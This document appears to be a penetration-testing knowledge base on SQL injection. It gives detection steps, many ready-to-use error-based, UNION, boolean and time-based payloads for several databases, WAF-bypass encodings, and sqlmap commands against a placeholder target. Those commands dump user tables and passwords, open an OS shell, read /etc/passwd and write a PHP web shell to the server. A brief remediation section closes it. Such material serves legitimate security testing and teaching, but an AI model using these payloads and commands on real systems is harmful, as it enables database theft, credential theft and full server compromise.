# SQL Injection (SQLi) Attack Knowledge Base

## Overview

SQL Injection is a code injection technique that exploits security vulnerabilities in an application's database layer. Attackers insert or "inject" malicious SQL statements into input fields, query parameters, or HTTP headers that are incorporated into SQL queries without proper sanitization.

- **OWASP Classification**: A03:2021 - Injection
- **Common Targets**: Login forms, search fields, URL parameters, REST API endpoints, any input that reaches a SQL query
- **Severity**: Critical (CVSS 9.0+)
- **Impact**: Data theft, authentication bypass, data modification/deletion, OS command execution, full database server compromise

## Detection Methods

### Manual Testing

1. **Single quote test**: Append `'` to parameters and observe error messages
2. **Boolean-based detection**: Compare responses between `AND 1=1` and `AND 1=2`
3. **Time-based detection**: Use `AND SLEEP(5)` or `WAITFOR DELAY '0:0:5'` and measure response time
4. **Error-based detection**: Inject syntax that causes database-specific errors

### Automated Detection

```bash
# sqlmap - basic scan
sqlmap -u "http://target.com/page?id=1" --batch

# sqlmap - POST request
sqlmap -u "http://target.com/login" --data="user=admin&pass=test" --batch

# sqlmap - with cookie/session
sqlmap -u "http://target.com/page?id=1" --cookie="PHPSESSID=abc123" --batch

# sqlmap - scan all parameters
sqlmap -u "http://target.com/page?id=1&name=test" --level=3 --risk=2 --batch

# sqlmap - through a request file (captured from Burp)
sqlmap -r request.txt --batch

# sqlmap - test specific parameter
sqlmap -u "http://target.com/page?id=1&name=test" -p id --batch
```

### Judgment Criteria

- Database error messages revealed in response (MySQL, PostgreSQL, MSSQL, Oracle, SQLite)
- Different response content for TRUE vs FALSE conditions
- Measurable time delay with time-based payloads
- HTTP 500 errors with certain characters (`'`, `"`, `)`, `;`)

## Exploitation Techniques

### Error-Based Payloads

```
' OR 1=1--
" OR 1=1--
' OR '1'='1
') OR ('1'='1
' UNION SELECT NULL--
' AND 1=CONVERT(int,(SELECT @@version))--
' AND extractvalue(1,concat(0x7e,(SELECT version())))--
' AND updatexml(1,concat(0x7e,(SELECT version())),1)--
```

### UNION-Based Payloads

```sql
-- Step 1: Determine column count
' ORDER BY 1--
' ORDER BY 2--
' ORDER BY 3--  (increment until error)

-- Step 2: Find displayable columns
' UNION SELECT NULL,NULL,NULL--
' UNION SELECT 1,'a',3--

-- Step 3: Extract data (MySQL)
' UNION SELECT 1,GROUP_CONCAT(schema_name),3 FROM information_schema.schemata--
' UNION SELECT 1,GROUP_CONCAT(table_name),3 FROM information_schema.tables WHERE table_schema=database()--
' UNION SELECT 1,GROUP_CONCAT(column_name),3 FROM information_schema.columns WHERE table_name='users'--
' UNION SELECT 1,GROUP_CONCAT(username,0x3a,password),3 FROM users--
```

### Boolean-Based Blind Payloads

```sql
-- Extract data character by character
' AND (SELECT SUBSTRING(username,1,1) FROM users LIMIT 1)='a'--
' AND ASCII(SUBSTRING((SELECT database()),1,1))>64--
' AND ASCII(SUBSTRING((SELECT database()),1,1))>96--
' AND ASCII(SUBSTRING((SELECT database()),1,1))=100--
```

### Time-Based Blind Payloads

```sql
-- MySQL
' AND SLEEP(5)--
' AND IF(1=1,SLEEP(5),0)--
' AND IF(ASCII(SUBSTRING(database(),1,1))>64,SLEEP(5),0)--

-- PostgreSQL
'; SELECT CASE WHEN (1=1) THEN pg_sleep(5) ELSE pg_sleep(0) END--

-- MSSQL
'; WAITFOR DELAY '0:0:5'--
'; IF (1=1) WAITFOR DELAY '0:0:5'--

-- Oracle
' AND 1=DBMS_PIPE.RECEIVE_MESSAGE('a',5)--
```

### Database-Specific Payloads

```sql
-- MySQL version
' UNION SELECT 1,@@version,3--

-- PostgreSQL version
' UNION SELECT 1,version(),3--

-- MSSQL version
' UNION SELECT 1,@@version,3--

-- Oracle version
' UNION SELECT NULL,banner,NULL FROM v$version--

-- SQLite version
' UNION SELECT 1,sqlite_version(),3--
```

### WAF/Filter Bypass Techniques

```sql
-- Case variation
' UnIoN SeLeCt 1,2,3--

-- Inline comments (MySQL)
' /*!UNION*/ /*!SELECT*/ 1,2,3--

-- Double URL encoding
%2527 (for ')

-- Using CHAR()
' UNION SELECT CHAR(97,100,109,105,110)--

-- Whitespace alternatives
' UNION%0aSELECT%0a1,2,3--
' UNION/**/SELECT/**/1,2,3--
' UNION%09SELECT%091,2,3--

-- No-space techniques
'UNION(SELECT(1),(2),(3))--

-- String concatenation bypass
CONCAT('sel','ect')  -- MySQL
'sel'||'ect'         -- Oracle/PostgreSQL

-- Hex encoding
0x61646d696e  (for 'admin')
```

### Advanced: sqlmap Exploitation

```bash
# Enumerate databases
sqlmap -u "http://target.com/page?id=1" --dbs --batch

# Enumerate tables
sqlmap -u "http://target.com/page?id=1" -D database_name --tables --batch

# Dump table contents
sqlmap -u "http://target.com/page?id=1" -D database_name -T users --dump --batch

# Get a shell
sqlmap -u "http://target.com/page?id=1" --os-shell --batch

# Read files from server
sqlmap -u "http://target.com/page?id=1" --file-read="/etc/passwd" --batch

# Write files to server
sqlmap -u "http://target.com/page?id=1" --file-write="shell.php" --file-dest="/var/www/html/shell.php" --batch

# Use tamper scripts for WAF bypass
sqlmap -u "http://target.com/page?id=1" --tamper=space2comment,between --batch

# Specify technique
sqlmap -u "http://target.com/page?id=1" --technique=BT --batch
# B=Boolean, E=Error, U=UNION, S=Stacked, T=Time, Q=Inline query

# Second-order injection
sqlmap -u "http://target.com/register" --data="user=test*&pass=test" --second-url="http://target.com/profile" --batch
```

## Verification Methods

1. **Confirm data extraction**: Successfully extract known data (version string, table names)
2. **Reproduce consistently**: Same payload produces same result on repeat
3. **Demonstrate impact**: Show ability to read sensitive data (usernames, password hashes)
4. **Document payloads**: Record exact HTTP requests and responses
5. **Evidence collection**:
   - Full HTTP request/response pairs
   - Screenshots of extracted data
   - sqlmap output logs

## Remediation Suggestions

### Quick Mitigations
- Enable WAF rules for SQL injection
- Implement input validation (whitelist allowed characters)
- Set database user to minimum required privileges
- Disable detailed error messages in production

### Root Cause Fixes
- Use parameterized queries / prepared statements everywhere
- Use ORM frameworks with parameterized queries
- Apply stored procedures with parameterized inputs
- Implement allowlist input validation
- Apply the principle of least privilege to database accounts
- Regular code reviews focusing on query construction patterns
